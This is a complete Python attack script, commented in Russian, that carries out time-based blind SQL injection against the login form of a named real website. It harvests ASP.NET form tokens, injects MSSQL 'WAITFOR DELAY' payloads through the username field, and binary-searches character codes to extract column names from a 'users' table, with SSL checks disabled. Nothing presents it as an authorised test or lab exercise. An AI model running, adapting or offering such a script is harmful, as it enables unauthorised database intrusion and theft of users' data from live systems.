import requests
import re
import urllib3
import time

# Отключаем SSL предупреждения
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= КОНФИГУРАЦИЯ =================
URL = "https://app.dimord.am/Login.aspx"
TARGET_DB = "Competition"
TARGET_TABLE = "users"

HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/x-www-form-urlencoded"
}

s = requests.Session()

def get_tokens():
    try:
        r = s.get(URL, headers=HEADERS, timeout=10, verify=False)
        vs = re.search(r'id="__VIEWSTATE" value="(.*?)"', r.text).group(1)
        gen = re.search(r'id="__VIEWSTATEGENERATOR" value="(.*?)"', r.text).group(1)
        ev = re.search(r'id="__EVENTVALIDATION" value="(.*?)"', r.text).group(1)
        return vs, gen, ev
    except Exception as e:
        print(f"[-] Ошибка получения токенов: {e}")
        exit()

def binary_column_name():
    tokens = get_tokens()
    column_name = ""

    for i in range(1, 30):
        low, high = 32, 126
        while low <= high:
            mid = (low + high) // 2
            injection = (
                f"') IF (UNICODE(SUBSTRING((SELECT TOP 1 COLUMN_NAME FROM {TARGET_DB}.INFORMATION_SCHEMA.COLUMNS "
                f"WHERE TABLE_NAME='{TARGET_TABLE}'), {i}, 1)) > {mid}) WAITFOR DELAY '0:0:2'--"
            )

            vs, gen, ev = tokens
            data = {
                "__VIEWSTATE": vs,
                "__VIEWSTATEGENERATOR": gen,
                "__EVENTVALIDATION": ev,
                "Logininfo$UserName": injection,
                "Logininfo$Password": "x",
                "Logininfo$LoginButton": "Mutq"
            }

            start = time.time()
            try:
                s.post(URL, data=data, headers=HEADERS, timeout=3, verify=False)
            except requests.exceptions.ReadTimeout:
                pass
            except Exception:
                pass

            if time.time() - start > 1.5:
                low = mid + 1
            else:
                high = mid - 1

        if low <= 32:
            break
        column_name += chr(low)

    return column_name

def main():
    print("[*] Получаем название первой колонки из таблицы users...")
    col = binary_column_name()
    if col:
        print(f"[+] Название первой колонки: {col}")
    else:
        print("[-] Не удалось извлечь колонку")

if __name__ == "__main__":
    main()
